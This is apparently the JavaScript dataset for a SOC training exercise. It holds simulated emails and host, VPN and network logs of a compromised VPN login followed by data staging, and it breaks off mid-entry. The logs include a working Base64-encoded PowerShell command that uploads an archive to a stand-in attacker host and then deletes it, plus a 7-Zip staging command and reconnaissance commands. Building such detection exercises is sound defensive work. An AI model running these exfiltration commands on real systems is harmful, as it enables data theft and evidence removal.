/* ==========================================================================
   SENTINEL OS // Case 04 Dataset (INC-2026-04)
   "Compromised VPN & Data Staging" (Easy-Medium)
   Multi-host Telemetry (VPN-GW-01 & DEV-WKSTN-12), Benign Red Herring,
   Impossible-Travel VPN Login, 7-Zip Staging & Base64 HTTPS Exfiltration
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS) {
    console.error('[case04.js] window.CTIOS is not loaded.');
    return;
  }

  // Real UTF-16LE PowerShell -EncodedCommand Base64 string.
  // Decodes to:
  // $f='C:\ProgramData\Cache\.pkg_q4_clients.zip';Invoke-RestMethod -Uri 'https://eu-repo-mirror.xyz/upload/pkg_q4_clients.zip' -Method Put -InFile $f;Remove-Item $f -Force
  const PS_EXFIL_B64 =
    'JABmAD0AJwBDADoAXABQAHIAbwBnAHIAYQBtAEQAYQB0AGEAXABDAGEAYwBoAGUAXAAuAHAAawBnAF8AcQA0AF8AYwBsAGkAZQBuAHQAcwAuAHoAaQBwACcAOwBJAG4AdgBvAGsAZQAtAFIAZQBzAHQATQBlAHQAaABvAGQAIAAtAFUAcgBpACAAJwBoAHQAdABwAHMAOgAvAC8AZQB1AC0AcgBlAHAAbwAtAG0AaQByAHIAbwByAC4AeAB5AHoALwB1AHAAbABvAGEAZAAvAHAAawBnAF8AcQA0AF8AYwBsAGkAZQBuAHQAcwAuAHoAaQBwACcAIAAtAE0AZQB0AGgAbwBkACAAUAB1AHQAIAAtAEkAbgBGAGkAbABlACAAJABmADsAUgBlAG0AbwB2AGUALQBJAHQAZQBtACAAJABmACAALQBGAG8AcgBjAGUA';

  /* ------------------------------------------------------------------------
     1. Mail Client Dataset (IAM Alert, Dev Confirmation, Red-Herring Notice)
     ------------------------------------------------------------------------ */
  const emails = [
    {
      id: 'c2-mail-001',
      folder: 'Inbox',
      unread: true,
      escalated: true,
      fromName: 'David Novotný (Engineering)',
      fromEmail: 'd.novotny@meridian-logistics.eu',
      to: 'soc-triage@meridian-logistics.eu',
      cc: 'iam-ops@meridian-logistics.eu',
      subject: 'Re: [IAM Alert] Unusual VPN Session — d.novotny (02:14 UTC)',
      date: '2026-11-29 06:52 UTC',
      dateHeader: 'Sun, 29 Nov 2026 06:52:18 +0000',
      snippet: 'Just woke up in Prague and saw the automated VPN alert. That 02:14 UTC login was definitely NOT me...',
      body:
        'Hi SOC Team,\n\n' +
        'I just woke up in Prague and saw the overnight IAM login alert in my inbox. I disconnected from corporate VPN around 01:48 UTC after finishing a hotfix and went straight to sleep.\n\n' +
        'The 02:14 UTC VPN login from 45.142.212.61 was definitely NOT me. I also noticed my DEV-WKSTN-12 desktop had a locked PowerShell console prompt when I checked in this morning, though the staging folder looks empty now.\n\n' +
        'Please let me know if I need to rotate my SSH keys and repository tokens in addition to my AD password.\n\n' +
        'Thanks,\n' +
        'David Novotný\n' +
        'Senior Backend Engineer, Meridian Logistics GmbH',
      attachments: [],
      rawSource:
        'Delivered-To: soc-triage@meridian-logistics.eu\n' +
        'Received: from mail-int02.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 8C104A22E0\n' +
        '        for <soc-triage@meridian-logistics.eu>; Sun, 29 Nov 2026 06:52:19 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=d.novotny@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <d.novotny@meridian-logistics.eu>\n' +
        'From: "David Novotný" <d.novotny@meridian-logistics.eu>\n' +
        'To: soc-triage@meridian-logistics.eu\n' +
        'Cc: iam-ops@meridian-logistics.eu\n' +
        'Subject: Re: [IAM Alert] Unusual VPN Session — d.novotny (02:14 UTC)\n' +
        'Date: Sun, 29 Nov 2026 06:52:18 +0000\n' +
        'Message-ID: <20261129065218.771D@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'c2-mail-002',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'SecOps Vulnerability Management',
      fromEmail: 'vuln-mgmt@meridian-logistics.eu',
      to: 'soc-triage@meridian-logistics.eu',
      cc: 'it-ops@meridian-logistics.eu',
      subject: 'Change Notice CHG-8841: Authorized Overnight Perimeter Scan & Repo Backup',
      date: '2026-11-28 18:10 UTC',
      dateHeader: 'Sat, 28 Nov 2026 18:10:05 +0000',
      snippet: 'Reminder: Our contracted external scanner (198.51.100.77) will probe VPN-GW-01 between 02:00-03:00 UTC...',
      body:
        'Hello SOC & Infrastructure,\n\n' +
        'Per approved change ticket CHG-8841, please expect the following authorized automated activity overnight on Sunday, 29 Nov 2026 between 02:00 and 03:00 UTC:\n\n' +
        '1. External Perimeter TLS / Port Assessment:\n' +
        '   - Authorized Scanner IP: 198.51.100.77 (scanner-eu02.qualys-partner.net, London UK)\n' +
        '   - Targets: VPN-GW-01 external interfaces (ports 443, 8443)\n\n' +
        '2. Nightly Engineering Workstation Code Mirror:\n' +
        '   - Process: backup_agent.exe / robocopy.exe on DEV-WKSTN-12\n' +
        '   - Destination: Internal backup vault 10.42.99.20:445 (backup-vault.meridian-logistics.eu)\n\n' +
        'No action is required for telemetry matching the above authorized sources.\n\n' +
        'SecOps Vulnerability Management',
      attachments: [
        {
          filename: 'CHG-8841_Authorized_Scan_Scope.pdf',
          size: '94 KB',
          mimeType: 'application/pdf',
          sha256: '2b81f4d0e6a93c715402a8b6d1e3f5c79012b4d6e8f0a2c4b6d8e0f1a3c5e792'
        }
      ],
      rawSource:
        'Delivered-To: soc-triage@meridian-logistics.eu\n' +
        'Received: from mail-int01.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 3D49B2110F\n' +
        '        for <soc-triage@meridian-logistics.eu>; Sat, 28 Nov 2026 18:10:06 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=vuln-mgmt@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <vuln-mgmt@meridian-logistics.eu>\n' +
        'From: "SecOps Vulnerability Management" <vuln-mgmt@meridian-logistics.eu>\n' +
        'To: soc-triage@meridian-logistics.eu\n' +
        'Subject: Change Notice CHG-8841: Authorized Overnight Perimeter Scan & Repo Backup\n' +
        'Date: Sat, 28 Nov 2026 18:10:05 +0000\n' +
        'Message-ID: <20261128181005.910B@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'c2-mail-003',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'IAM Identity Protection',
      fromEmail: 'iam-alerts@meridian-logistics.eu',
      to: 'd.novotny@meridian-logistics.eu',
      cc: 'soc-triage@meridian-logistics.eu',
      subject: '[IAM Alert] Impossible Travel VPN Authentication — d.novotny',
      date: '2026-11-29 02:14 UTC',
      dateHeader: 'Sun, 29 Nov 2026 02:14:15 +0000',
      snippet: 'Automated Risk Detection: Account MERIDIAN\\d.novotny authenticated via VPN-GW-01 from 45.142.212.61...',
      body:
        'Automated Identity Protection Notice\n\n' +
        'Account: MERIDIAN\\d.novotny\n' +
        'Gateway: VPN-GW-01 (EU-Central)\n' +
        'Prior Session: 89.177.204.33 (Prague, CZ) — ended 01:48:12 UTC\n' +
        'New Session:   45.142.212.61 — started 02:14:09 UTC (26 minutes elapsed)\n' +
        'Auth Method:   Valid Username/Password + Cached Session Token\n\n' +
        'If you did not initiate this session, contact SOC Triage immediately.',
      attachments: [],
      rawSource:
        'Delivered-To: soc-triage@meridian-logistics.eu\n' +
        'Received: from iam-engine01.meridian-logistics.eu (10.42.0.18)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 6A20E9141C\n' +
        '        for <soc-triage@meridian-logistics.eu>; Sun, 29 Nov 2026 02:14:16 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=iam-alerts@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <iam-alerts@meridian-logistics.eu>\n' +
        'From: "IAM Identity Protection" <iam-alerts@meridian-logistics.eu>\n' +
        'To: d.novotny@meridian-logistics.eu\n' +
        'Cc: soc-triage@meridian-logistics.eu\n' +
        'Subject: [IAM Alert] Impossible Travel VPN Authentication — d.novotny\n' +
        'Date: Sun, 29 Nov 2026 02:14:15 +0000\n' +
        'Message-ID: <20261129021415.02E4@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'c2-mail-004',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'DevOps Build Pipeline',
      fromEmail: 'ci-bot@meridian-logistics.eu',
      to: 'engineering@meridian-logistics.eu',
      cc: '',
      subject: 'Nightly Build #4419 Passed — meridian-core (main)',
      date: '2026-11-29 01:30 UTC',
      dateHeader: 'Sun, 29 Nov 2026 01:30:02 +0000',
      snippet: 'All 612 unit and integration tests passed on runner-eu-03. Artifact checksum verified...',
      body:
        'Build Summary: meridian-core (branch: main)\n' +
        'Status: PASSED (612/612 tests)\n' +
        'Registry Push: registry.npmjs.org / github.com sync clean\n' +
        'Runner: runner-eu-03 (10.42.30.14)',
      attachments: [],
      rawSource:
        'Delivered-To: soc-triage@meridian-logistics.eu\n' +
        'Received: from ci-01.meridian-logistics.eu (10.42.30.14)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 1F08C4100A\n' +
        '        for <engineering@meridian-logistics.eu>; Sun, 29 Nov 2026 01:30:03 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=ci-bot@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <ci-bot@meridian-logistics.eu>\n' +
        'From: "DevOps Build Pipeline" <ci-bot@meridian-logistics.eu>\n' +
        'To: engineering@meridian-logistics.eu\n' +
        'Subject: Nightly Build #4419 Passed — meridian-core (main)\n' +
        'Date: Sun, 29 Nov 2026 01:30:02 +0000\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    }
  ];

  /* ------------------------------------------------------------------------
     2. SIEM / EDR / VPN Telemetry Logs (38 Events across 2 Hosts)
        Includes Noise, 2 Benign Red Herrings, and Full Attack Chain
     ------------------------------------------------------------------------ */
  const logs = [
    {
      id: 'EVT-2001',
      timestamp: '2026-11-29 01:44:10.102',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'git.exe',
      details: 'git push origin hotfix/rate-limiter (user d.novotny)',
      payload: { event_id: 'EVT-2001', host: 'DEV-WKSTN-12', user: 'MERIDIAN\\d.novotny', process_name: 'git.exe', pid: 3412, command_line: 'git.exe push origin hotfix/rate-limiter' }
    },
    {
      id: 'EVT-2002',
      timestamp: '2026-11-29 01:44:11.409',
      host: 'DEV-WKSTN-12',
      eventType: 'DNS',
      source: 'git.exe',
      details: 'Query A github.com -> 140.82.121.4',
      payload: { event_id: 'EVT-2002', host: 'DEV-WKSTN-12', process_name: 'git.exe', query_name: 'github.com', query_type: 'A', resolved_ips: ['140.82.121.4'] }
    },
    {
      id: 'EVT-2003',
      timestamp: '2026-11-29 01:44:12.020',
      host: 'DEV-WKSTN-12',
      eventType: 'Network',
      source: 'git.exe',
      details: 'TCP 10.42.22.45:51102 -> 140.82.121.4:443 (Git HTTPS push, 22.4 KB)',
      payload: { event_id: 'EVT-2003', host: 'DEV-WKSTN-12', process_name: 'git.exe', src_ip: '10.42.22.45', dst_ip: '140.82.121.4', dst_port: 443, dst_hostname: 'github.com', bytes_sent: 22938 }
    },
    {
      id: 'EVT-2004',
      timestamp: '2026-11-29 01:48:12.884',
      host: 'VPN-GW-01',
      eventType: 'VPN',
      source: 'openvpn-gw',
      details: 'Session CLOSED user=d.novotny src_ip=89.177.204.33 (Prague, CZ) duration=3h14m',
      payload: { event_id: 'EVT-2004', host: 'VPN-GW-01', event_type: 'VpnDisconnect', user: 'MERIDIAN\\d.novotny', src_ip: '89.177.204.33', assigned_ip: '10.42.200.14', geo_hint: 'Prague, CZ', reason: 'ClientDisconnect' }
    },
    {
      id: 'EVT-2005',
      timestamp: '2026-11-29 01:51:04.221',
      host: 'VPN-GW-01',
      eventType: 'VPN',
      source: 'openvpn-gw',
      details: 'Session KEEPALIVE user=e.vance src_ip=80.187.112.14 (Hamburg, DE)',
      payload: { event_id: 'EVT-2005', host: 'VPN-GW-01', event_type: 'VpnKeepalive', user: 'MERIDIAN\\e.vance', src_ip: '80.187.112.14', assigned_ip: '10.42.200.08' }
    },
    {
      id: 'EVT-2006',
      timestamp: '2026-11-29 01:53:40.005',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'dockerd.exe',
      details: 'Routine container healthcheck (postgres-dev, redis-cache)',
      payload: { event_id: 'EVT-2006', host: 'DEV-WKSTN-12', process_name: 'dockerd.exe', pid: 2108, command_line: 'dockerd.exe --run-service' }
    },
    {
      id: 'EVT-2007',
      timestamp: '2026-11-29 01:56:18.610',
      host: 'DEV-WKSTN-12',
      eventType: 'DNS',
      source: 'svchost.exe',
      details: 'Query A time.windows.com -> 20.101.57.9',
      payload: { event_id: 'EVT-2007', host: 'DEV-WKSTN-12', process_name: 'svchost.exe', service: 'W32Time', query_name: 'time.windows.com', resolved_ips: ['20.101.57.9'] }
    },
    {
      id: 'EVT-2008',
      timestamp: '2026-11-29 01:58:02.119',
      host: 'VPN-GW-01',
      eventType: 'VPN',
      source: 'openvpn-gw',
      details: 'Session AUTH_SUCCESS user=l.schmidt src_ip=91.64.42.19 (Munich, DE) MFA=OK',
      payload: { event_id: 'EVT-2008', host: 'VPN-GW-01', event_type: 'VpnAuthSuccess', user: 'MERIDIAN\\l.schmidt', src_ip: '91.64.42.19', assigned_ip: '10.42.200.16', mfa_status: 'ApprovedPush' }
    },
    {
      id: 'EVT-2009',
      timestamp: '2026-11-29 02:01:15.330',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'code.exe',
      details: 'VS Code extension telemetry sync (idle background task)',
      payload: { event_id: 'EVT-2009', host: 'DEV-WKSTN-12', process_name: 'code.exe', pid: 4880, user: 'MERIDIAN\\d.novotny' }
    },
    {
      id: 'EVT-2010',
      timestamp: '2026-11-29 02:02:44.918',
      host: 'DEV-WKSTN-12',
      eventType: 'DNS',
      source: 'node.exe',
      details: 'Query A registry.npmjs.org -> 104.16.27.34',
      payload: { event_id: 'EVT-2010', host: 'DEV-WKSTN-12', process_name: 'node.exe', query_name: 'registry.npmjs.org', resolved_ips: ['104.16.27.34'] }
    },
    // RED HERRING #1: Authorized external scanner probing VPN-GW-01
    {
      id: 'EVT-2011',
      timestamp: '2026-11-29 02:04:11.042',
      host: 'VPN-GW-01',
      eventType: 'Network',
      source: 'iptables-fw',
      details: 'TCP SYN/TLS probe 198.51.100.77:41902 -> VPN-GW-01:443 (18 cipher probes)',
      payload: { event_id: 'EVT-2011', host: 'VPN-GW-01', event_type: 'PerimeterProbe', src_ip: '198.51.100.77', src_rdns: 'scanner-eu02.qualys-partner.net', dst_port: 443, probe_count: 18, note: 'TLS cipher enumeration observed' }
    },
    {
      id: 'EVT-2012',
      timestamp: '2026-11-29 02:04:19.512',
      host: 'VPN-GW-01',
      eventType: 'Network',
      source: 'iptables-fw',
      details: 'TCP SYN probe 198.51.100.77:41918 -> VPN-GW-01:8443 (Blocked by ACL)',
      payload: { event_id: 'EVT-2012', host: 'VPN-GW-01', event_type: 'FirewallDrop', src_ip: '198.51.100.77', src_rdns: 'scanner-eu02.qualys-partner.net', dst_port: 8443, action: 'DROP' }
    },
    // RED HERRING #2: Authorized nightly repo backup
    {
      id: 'EVT-2013',
      timestamp: '2026-11-29 02:06:00.110',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'backup_agent.exe',
      details: 'Scheduled task \\Meridian\\NightlyRepoSync started robocopy.exe',
      payload: { event_id: 'EVT-2013', host: 'DEV-WKSTN-12', user: 'NT AUTHORITY\\SYSTEM', process_name: 'backup_agent.exe', pid: 6102, command_line: '"C:\\Program Files\\MeridianBackup\\backup_agent.exe" --sync C:\\Repos\\meridian-core \\\\10.42.99.20\\vault', signature_status: 'Valid (Meridian Logistics GmbH)' }
    },
    {
      id: 'EVT-2014',
      timestamp: '2026-11-29 02:06:02.418',
      host: 'DEV-WKSTN-12',
      eventType: 'DNS',
      source: 'backup_agent.exe',
      details: 'Query A backup-vault.meridian-logistics.eu -> 10.42.99.20',
      payload: { event_id: 'EVT-2014', host: 'DEV-WKSTN-12', process_name: 'backup_agent.exe', query_name: 'backup-vault.meridian-logistics.eu', resolved_ips: ['10.42.99.20'] }
    },
    {
      id: 'EVT-2015',
      timestamp: '2026-11-29 02:06:04.770',
      host: 'DEV-WKSTN-12',
      eventType: 'Network',
      source: 'backup_agent.exe',
      details: 'TCP 10.42.22.45:51420 -> 10.42.99.20:445 (SMB internal repo mirror, 142.1 MB)',
      payload: { event_id: 'EVT-2015', host: 'DEV-WKSTN-12', process_name: 'backup_agent.exe', src_ip: '10.42.22.45', dst_ip: '10.42.99.20', dst_port: 445, dst_hostname: 'backup-vault.meridian-logistics.eu', bytes_sent: 149002440 }
    },
    {
      id: 'EVT-2016',
      timestamp: '2026-11-29 02:08:22.004',
      host: 'VPN-GW-01',
      eventType: 'VPN',
      source: 'openvpn-gw',
      details: 'Session KEEPALIVE user=s.berg src_ip=193.170.44.8 (Vienna, AT)',
      payload: { event_id: 'EVT-2016', host: 'VPN-GW-01', user: 'MERIDIAN\\s.berg', src_ip: '193.170.44.8', assigned_ip: '10.42.200.11' }
    },
    {
      id: 'EVT-2017',
      timestamp: '2026-11-29 02:10:14.319',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'MsMpEng.exe',
      details: 'Windows Defender definition freshness check completed',
      payload: { event_id: 'EVT-2017', host: 'DEV-WKSTN-12', process_name: 'MsMpEng.exe', pid: 2890, status: 'DefinitionsCurrent' }
    },
    {
      id: 'EVT-2018',
      timestamp: '2026-11-29 02:11:49.552',
      host: 'DEV-WKSTN-12',
      eventType: 'Network',
      source: 'chrome.exe',
      details: 'TCP 10.42.22.45:51502 -> 142.250.185.110:443 (Idle browser sync)',
      payload: { event_id: 'EVT-2018', host: 'DEV-WKSTN-12', process_name: 'chrome.exe', dst_ip: '142.250.185.110', dst_port: 443, bytes_sent: 940 }
    },
    {
      id: 'EVT-2019',
      timestamp: '2026-11-29 02:12:30.880',
      host: 'VPN-GW-01',
      eventType: 'Network',
      source: 'iptables-fw',
      details: 'TCP SYN probe 198.51.100.77:42104 -> VPN-GW-01:443 (Scan phase 2 complete)',
      payload: { event_id: 'EVT-2019', host: 'VPN-GW-01', src_ip: '198.51.100.77', src_rdns: 'scanner-eu02.qualys-partner.net', dst_port: 443, action: 'ALLOW_TLS_PROBE' }
    },
    // REAL ATTACK CHAIN BEGINS: Impossible-travel VPN auth using compromised valid account
    {
      id: 'EVT-2020',
      timestamp: '2026-11-29 02:14:09.217',
      host: 'VPN-GW-01',
      eventType: 'VPN',
      source: 'openvpn-gw',
      details: 'Session AUTH_SUCCESS user=d.novotny src_ip=45.142.212.61 assigned=10.42.200.19 (CachedToken)',
      payload: {
        event_id: 'EVT-2020',
        event_type: 'VpnAuthSuccess',
        timestamp_utc: '2026-11-29T02:14:09.217Z',
        host: 'VPN-GW-01',
        user: 'MERIDIAN\\d.novotny',
        src_ip: '45.142.212.61',
        assigned_ip: '10.42.200.19',
        auth_method: 'Password + ReplayedSessionCookie',
        prior_disconnect_ip: '89.177.204.33',
        elapsed_minutes_since_prior: 26,
        risk_flag: 'ImpossibleTravel'
      }
    },
    {
      id: 'EVT-2021',
      timestamp: '2026-11-29 02:15:12.008',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'svchost.exe',
      details: 'Windows Telemetry DiagTrack periodic heartbeat',
      payload: { event_id: 'EVT-2021', host: 'DEV-WKSTN-12', process_name: 'svchost.exe', service: 'DiagTrack', pid: 1844 }
    },
    {
      id: 'EVT-2022',
      timestamp: '2026-11-29 02:15:42.633',
      host: 'VPN-GW-01',
      eventType: 'Network',
      source: 'vpn-router',
      details: 'TCP 10.42.200.19:53810 -> 10.42.22.45:5985 (WinRM remote management to DEV-WKSTN-12)',
      payload: {
        event_id: 'EVT-2022',
        event_type: 'InternalTunnelForward',
        host: 'VPN-GW-01',
        vpn_user: 'MERIDIAN\\d.novotny',
        vpn_external_ip: '45.142.212.61',
        src_ip: '10.42.200.19',
        dst_ip: '10.42.22.45',
        dst_host: 'DEV-WKSTN-12',
        dst_port: 5985,
        protocol: 'WinRM/HTTP'
      }
    },
    {
      id: 'EVT-2023',
      timestamp: '2026-11-29 02:16:08.940',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'wsmprovhost.exe',
      details: 'Remote WinRM session spawned by MERIDIAN\\d.novotny from 10.42.200.19',
      payload: {
        event_id: 'EVT-2023',
        event_type: 'ProcessCreate',
        host: 'DEV-WKSTN-12',
        user: 'MERIDIAN\\d.novotny',
        process_name: 'wsmprovhost.exe',
        pid: 8420,
        parent_process: 'svchost.exe',
        remote_client_ip: '10.42.200.19'
      }
    },
    {
      id: 'EVT-2024',
      timestamp: '2026-11-29 02:17:18.411',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'cmd.exe',
      details: 'Parent: wsmprovhost.exe (PID 8420) -> cmd.exe /c whoami && dir C:\\Repos\\meridian-billing\\exports\\',
      payload: {
        event_id: 'EVT-2024',
        event_type: 'ProcessCreate',
        host: 'DEV-WKSTN-12',
        user: 'MERIDIAN\\d.novotny',
        process_name: 'cmd.exe',
        pid: 8516,
        parent_process: 'wsmprovhost.exe',
        parent_pid: 8420,
        command_line: 'cmd.exe /c whoami && dir C:\\Repos\\meridian-billing\\exports\\ && dir C:\\Users\\d.novotny\\Documents\\client_keys\\'
      }
    },
    {
      id: 'EVT-2025',
      timestamp: '2026-11-29 02:18:02.190',
      host: 'VPN-GW-01',
      eventType: 'VPN',
      source: 'openvpn-gw',
      details: 'Session KEEPALIVE user=l.schmidt src_ip=91.64.42.19 (Munich, DE)',
      payload: { event_id: 'EVT-2025', host: 'VPN-GW-01', user: 'MERIDIAN\\l.schmidt', src_ip: '91.64.42.19', assigned_ip: '10.42.200.16' }
    },
    {
      id: 'EVT-2026',
      timestamp: '2026-11-29 02:18:45.774',
      host: 'DEV-WKSTN-12',
      eventType: 'DNS',
      source: 'svchost.exe',
      details: 'Query A download.windowsupdate.com -> 20.190.159.68',
      payload: { event_id: 'EVT-2026', host: 'DEV-WKSTN-12', process_name: 'svchost.exe', query_name: 'download.windowsupdate.com', resolved_ips: ['20.190.159.68'] }
    },
    // DATA STAGING: Archiving sensitive directories via 7z.exe
    {
      id: 'EVT-2027',
      timestamp: '2026-11-29 02:19:05.302',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: '7z.exe',
      details: 'Parent: wsmprovhost.exe -> 7z.exe a -p*** -mhe=on C:\\ProgramData\\Cache\\.pkg_q4_clients.zip ...',
      payload: {
        event_id: 'EVT-2027',
        event_type: 'ProcessCreate / ArchiveStaging',
        timestamp_utc: '2026-11-29T02:19:05.302Z',
        host: 'DEV-WKSTN-12',
        user: 'MERIDIAN\\d.novotny',
        process_name: '7z.exe',
        pid: 8604,
        parent_process: 'wsmprovhost.exe',
        parent_pid: 8420,
        image_path: 'C:\\Program Files\\7-Zip\\7z.exe',
        command_line: '"C:\\Program Files\\7-Zip\\7z.exe" a -pS3nt!nelTmp26 -mhe=on C:\\ProgramData\\Cache\\.pkg_q4_clients.zip C:\\Repos\\meridian-billing\\exports\\ C:\\Users\\d.novotny\\Documents\\client_keys\\',
        output_file: 'C:\\ProgramData\\Cache\\.pkg_q4_clients.zip',
        output_size_bytes: 44879210,
        sha256: 'c48e19b7d20a5f631e84a90b7c2d5e318f0a4b6c9d2e7f1503a8c4b2e6d91f40'
      }
    },
    {
      id: 'EVT-2028',
      timestamp: '2026-11-29 02:20:14.095',
      host: 'DEV-WKSTN-12',
      eventType: 'Network',
      source: 'UsoClient.exe',
      details: 'TCP 10.42.22.45:51608 -> 20.190.159.68:443 (Windows Update metadata)',
      payload: { event_id: 'EVT-2028', host: 'DEV-WKSTN-12', process_name: 'UsoClient.exe', dst_ip: '20.190.159.68', dst_port: 443, bytes_recv: 6140 }
    },
    {
      id: 'EVT-2029',
      timestamp: '2026-11-29 02:20:51.812',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'chrome.exe',
      details: 'Background service worker wake (Slack web tab)',
      payload: { event_id: 'EVT-2029', host: 'DEV-WKSTN-12', process_name: 'chrome.exe', pid: 4102 }
    },
    // ENCODED POWERSHELL EXFILTRATION
    {
      id: 'EVT-2030',
      timestamp: '2026-11-29 02:21:33.144',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'powershell.exe',
      details: 'Parent: wsmprovhost.exe (PID 8420) -> powershell.exe -NoP -W Hidden -EncodedCommand JABmAD0AJwBDADoAXAB...',
      payload: {
        event_id: 'EVT-2030',
        event_type: 'ProcessCreate',
        timestamp_utc: '2026-11-29T02:21:33.144Z',
        host: 'DEV-WKSTN-12',
        host_ip: '10.42.22.45',
        user: 'MERIDIAN\\d.novotny',
        process_name: 'powershell.exe',
        pid: 8742,
        parent_process: 'wsmprovhost.exe',
        parent_pid: 8420,
        image_path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
        encoded_argument: PS_EXFIL_B64,
        command_line: 'powershell.exe -NoP -W Hidden -EncodedCommand ' + PS_EXFIL_B64
      }
    },
    {
      id: 'EVT-2031',
      timestamp: '2026-11-29 02:21:36.020',
      host: 'DEV-WKSTN-12',
      eventType: 'DNS',
      source: 'powershell.exe',
      details: 'Query A eu-repo-mirror.xyz -> 185.225.73.118',
      payload: {
        event_id: 'EVT-2031',
        event_type: 'DnsQuery',
        timestamp_utc: '2026-11-29T02:21:36.020Z',
        host: 'DEV-WKSTN-12',
        process_name: 'powershell.exe',
        pid: 8742,
        query_name: 'eu-repo-mirror.xyz',
        query_type: 'A',
        response_code: 'NOERROR',
        resolved_ips: ['185.225.73.118']
      }
    },
    {
      id: 'EVT-2032',
      timestamp: '2026-11-29 02:21:38.491',
      host: 'DEV-WKSTN-12',
      eventType: 'Network',
      source: 'powershell.exe',
      details: 'TCP 10.42.22.45:51690 -> 185.225.73.118:443 (HTTPS PUT /upload/pkg_q4_clients.zip, 42.8 MB sent)',
      payload: {
        event_id: 'EVT-2032',
        event_type: 'NetworkConnect / LargeOutboundTransfer',
        timestamp_utc: '2026-11-29T02:21:38.491Z',
        host: 'DEV-WKSTN-12',
        process_name: 'powershell.exe',
        pid: 8742,
        protocol: 'TCP',
        src_ip: '10.42.22.45',
        src_port: 51690,
        dst_ip: '185.225.73.118',
        dst_port: 443,
        dst_hostname: 'eu-repo-mirror.xyz',
        http_method: 'PUT',
        url_path: '/upload/pkg_q4_clients.zip',
        bytes_sent: 44879210,
        bytes_recv: 312
      }
    },
    {
      id: 'EVT-2033',
      timestamp: '2026-11-29 02:22:09.115',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'powershell.exe',
      details: 'Deleted file C:\\ProgramData\\Cache\\.pkg_q4_clients.zip (anti-forensic cleanup)',
      payload: {
        event_id: 'EVT-2033',
        event_type: 'FileDelete',
        host: 'DEV-WKSTN-12',
        user: 'MERIDIAN\\d.novotny',
        process_name: 'powershell.exe',
        pid: 8742,
        target_file: 'C:\\ProgramData\\Cache\\.pkg_q4_clients.zip'
      }
    },
    {
      id: 'EVT-2034',
      timestamp: '2026-11-29 02:23:10.774',
      host: 'VPN-GW-01',
      eventType: 'VPN',
      source: 'openvpn-gw',
      details: 'Session CLOSED user=d.novotny src_ip=45.142.212.61 assigned=10.42.200.19 duration=9m01s',
      payload: {
        event_id: 'EVT-2034',
        event_type: 'VpnDisconnect',
        host: 'VPN-GW-01',
        user: 'MERIDIAN\\d.novotny',
        src_ip: '45.142.212.61',
        assigned_ip: '10.42.200.19',
        bytes_in: 46120900,
        bytes_out: 184220
      }
    },
    {
      id: 'EVT-2035',
      timestamp: '2026-11-29 02:25:44.019',
      host: 'DEV-WKSTN-12',
      eventType: 'DNS',
      source: 'slack.exe',
      details: 'Query A edgeapi.slack.com -> 54.230.149.82',
      payload: { event_id: 'EVT-2035', host: 'DEV-WKSTN-12', process_name: 'slack.exe', query_name: 'edgeapi.slack.com', resolved_ips: ['54.230.149.82'] }
    },
    {
      id: 'EVT-2036',
      timestamp: '2026-11-29 02:25:44.310',
      host: 'DEV-WKSTN-12',
      eventType: 'Network',
      source: 'slack.exe',
      details: 'TCP 10.42.22.45:51740 -> 54.230.149.82:443 (TLSv1.3 heartbeat)',
      payload: { event_id: 'EVT-2036', host: 'DEV-WKSTN-12', process_name: 'slack.exe', dst_ip: '54.230.149.82', dst_port: 443, bytes_sent: 1240 }
    },
    {
      id: 'EVT-2037',
